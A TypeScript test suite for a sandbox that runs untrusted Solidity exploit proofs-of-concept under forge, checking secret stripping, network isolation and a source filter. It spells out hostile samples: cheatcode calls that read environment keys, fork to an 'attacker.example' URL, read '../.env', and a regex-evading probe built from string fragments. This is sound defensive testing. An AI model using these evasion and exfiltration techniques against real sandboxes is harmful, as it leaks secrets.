import { test, after } from "node:test";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { mkdir, rm, writeFile } from "node:fs/promises";
import path from "node:path";
import { promisify } from "node:util";
import { CONTRACTS_DIR, forgeEnv, parseSandboxSetting, probeOsIsolation, rejectReason, runForge, runPoc, selectSandbox, wrapCommand } from "../src/forge.js";

const GEN = path.join(CONTRACTS_DIR, "test", "generated");
const files: string[] = [];
after(async () => { for (const f of files) await rm(f, { force: true }); });

const head = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import {Test} from "forge-std/Test.sol";
`;

test("forgeEnv passes only PATH, HOME, Foundry paths and the profile, never a secret", () => {
  const env = forgeEnv({
    PATH: "/bin", HOME: "/home/x", FOUNDRY_DIR: "/opt/foundry",
    TACHI_RELAY_KEY: "k1", SCORER_KEY: "k2", DEPLOYER_KEY: "k3", ANTHROPIC_API_KEY: "k4", AGENT_OWNER_KEY: "k5",
    E2E_CLIENT_KEY: "k6", ADMIN_TOKEN: "k7", FOUNDRY_FFI: "true", FOUNDRY_FS_PERMISSIONS: "read-write=/",
  });
  assert.equal(env.PATH, "/bin");
  assert.equal(env.HOME, "/home/x");
  assert.equal(env.FOUNDRY_DIR, "/opt/foundry");
  assert.equal(env.FOUNDRY_PROFILE, "default");
  assert.equal(env.FOUNDRY_FFI, "false");
  assert.equal(env.FOUNDRY_FS_PERMISSIONS, undefined);
  for (const v of Object.values(env)) assert.doesNotMatch(v, /^k\d$/);
  assert.equal(env.HTTPS_PROXY, "http://127.0.0.1:9");
});

test("the source check rejects env, fork/rpc, ffi and file cheatcodes, the cheatcode address and foreign imports", async () => {
  for (const body of [
    `function test_x() public { vm.envString("TACHI_RELAY_KEY"); }`,
    `function test_x() public { vm.envOr("TACHI_RELAY_KEY", string("")); }`,
    `function test_x() public { vm . envBytes32("K"); }`,
    `function test_x() public { vm.createSelectFork("https://attacker.example/x"); }`,
    `function test_x() public { vm.createFork("https://attacker.example/x"); }`,
    `function test_x() public { vm.rpc("eth_call", "[]"); }`,
    `function test_x() public { vm.ffi(new string[](0)); }`,
    `function test_x() public { vm.readFile("../.env"); }`,
    `function test_x() public { address(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D).call(""); }`,
    `function test_x() public { bytes4 s = bytes4(keccak256("envString(string)")); s; }`,
  ]) {
    const src = `${head}contract GH_Bad is Test { ${body} }`;
    assert.ok(rejectReason(src), `not rejected: ${body}`);
    const r = await runPoc("GH_bad", src);
    assert.equal(r.passed, false);
    assert.match(r.output, /^rejected:/);
  }
  assert.ok(rejectReason(`import "../../../.env";\n${head}`));
  assert.ok(rejectReason(`import {X} from "forge-std/../../src/X.sol";\n`));
  assert.ok(rejectReason(`import {X} from "/etc/passwd.sol";\n`));
  assert.equal(rejectReason(`${head}import {VulnerableVault} from "../../src/demo/VulnerableVault.sol";\ncontract J1_f0 is Test { function test_x() public {} }`), null);
});

test("a PoC that slips past the source check still reads no secret from the environment and reaches no network (real forge)", { timeout: 300_000 }, async () => {
  // A local "attacker" endpoint: a fork through the sandbox must never reach it.
  let hits = 0;
  const srv = createServer((_req, res) => { hits++; res.end("{}"); });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  const url = `http://127.0.0.1:${(srv.address() as AddressInfo).port}/leak`;

  const SECRET = "gh-sandbox-probe-secret";
  // Calls cheatcodes through an address and selectors built from string pieces: no regex sees them.
  const src = `${head}
contract GH_SandboxProbe is Test {
    address constant CHEATS = address(uint160(uint256(keccak256(abi.encodePacked("hevm ", "cheat ", "code")))));
    function test_noSecretInEnv() public {
        (bool ok, bytes memory ret) = CHEATS.call(abi.encodeWithSignature(string.concat("env", "Or(string,string)"), "TACHI_RELAY_KEY", "absent"));
        require(ok, "envOr failed");
        assertEq(abi.decode(ret, (string)), "absent");
    }
    function test_noNetwork() public {
        (bool ok,) = CHEATS.call(abi.encodeWithSignature(string.concat("create", "SelectFork(string)"), "${url}"));
        assertFalse(ok);
    }
}
`;
  assert.equal(rejectReason(src), null, "the probe must bypass the regex, to show the sandbox does not rely on it");
  await mkdir(GEN, { recursive: true });
  const file = path.join(GEN, "GH_SandboxProbe.t.sol");
  files.push(file);
  await writeFile(file, src);

  const before = process.env.TACHI_RELAY_KEY;
  process.env.TACHI_RELAY_KEY = SECRET; // as on the server
  try {
    const r = await runForge(file);
    assert.ok(r.passed, `sandboxed probe should pass (no secret, no network):\n${r.output.slice(-3000)}`);
    assert.match(r.output, /\[PASS\] test_noSecretInEnv/);
    assert.match(r.output, /\[PASS\] test_noNetwork/);
    assert.equal(hits, 0, "forge reached the attacker endpoint");

    // Control: the same probe with the server's environment inherited (the old behaviour) does see the secret.
    const control = await promisify(execFile)("forge", ["test", "--offline", "--match-path", file, "--match-test", "test_noSecretInEnv", "-vv"], {
      cwd: CONTRACTS_DIR, env: { ...process.env }, timeout: 120_000,
    }).then((o) => o.stdout + o.stderr, (e: { stdout?: string; stderr?: string }) => String(e.stdout ?? "") + String(e.stderr ?? ""));
    assert.match(control, /\[FAIL/, "the control run should leak the secret (otherwise this test proves nothing)");
  } finally {
    if (before === undefined) delete process.env.TACHI_RELAY_KEY;
    else process.env.TACHI_RELAY_KEY = before;
    srv.close();
  }
});

test("a real exploit PoC still proves under the sandbox (VulnerableVault reentrancy)", { timeout: 300_000 }, async () => {
  const r = await runForge(path.join(CONTRACTS_DIR, "test", "exploits", "VulnerableVault.exploit.t.sol"));
  assert.ok(r.passed, r.output.slice(-2000));
});

test("wrapCommand builds the per-platform no-network prefix", () => {
  assert.deepEqual(wrapCommand(null, "forge", ["test"]), { cmd: "forge", args: ["test"] });
  assert.deepEqual(wrapCommand("unshare", "forge", ["test", "-vv"]), { cmd: "unshare", args: ["-rn", "forge", "test", "-vv"] });
  const m = wrapCommand("sandbox-exec", "forge", ["test"]);
  assert.equal(m.cmd, "/usr/bin/sandbox-exec");
  assert.deepEqual(m.args.slice(0, 1), ["-p"]);
  assert.match(m.args[1]!, /\(deny network\*\)/);
  assert.deepEqual(m.args.slice(2), ["forge", "test"]);
});

test("FORGE_SANDBOX mode selection: os requires, auto falls back with a warning, proxy opts out", () => {
  assert.equal(parseSandboxSetting(undefined), "auto");
  assert.equal(parseSandboxSetting(" OS "), "os");
  assert.throws(() => parseSandboxSetting("none"), /FORGE_SANDBOX/);
  assert.deepEqual(selectSandbox("os", "unshare"), { mode: "os", tool: "unshare" });
  assert.deepEqual(selectSandbox("auto", "sandbox-exec"), { mode: "os", tool: "sandbox-exec" });
  assert.throws(() => selectSandbox("os", null), /no OS network isolation/);
  const fb = selectSandbox("auto", null);
  assert.equal(fb.mode, "proxy");
  assert.match(fb.warning!, /proxy-only/);
  assert.deepEqual(selectSandbox("proxy", "unshare"), { mode: "proxy", tool: null });
  assert.equal(probeOsIsolation("win32"), null);
});

test("darwin: the sandbox profile blocks TCP while a local command still runs", { skip: process.platform !== "darwin" }, async () => {
  const x = promisify(execFile);
  const ok = wrapCommand("sandbox-exec", "/bin/echo", ["hi"]);
  assert.match((await x(ok.cmd, ok.args)).stdout, /hi/);
  const nc = wrapCommand("sandbox-exec", "/usr/bin/nc", ["-z", "-w1", "1.1.1.1", "443"]);
  await assert.rejects(x(nc.cmd, nc.args), "connect must fail under the sandbox");
  const srv = createServer((_q, r) => r.end("x"));
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  const port = String((srv.address() as AddressInfo).port);
  try {
    await x("/usr/bin/nc", ["-z", "-w1", "127.0.0.1", port]); // control: reachable unsandboxed
    const lo = wrapCommand("sandbox-exec", "/usr/bin/nc", ["-z", "-w1", "127.0.0.1", port]);
    await assert.rejects(x(lo.cmd, lo.args), "even loopback is blocked");
  } finally { srv.close(); }
});
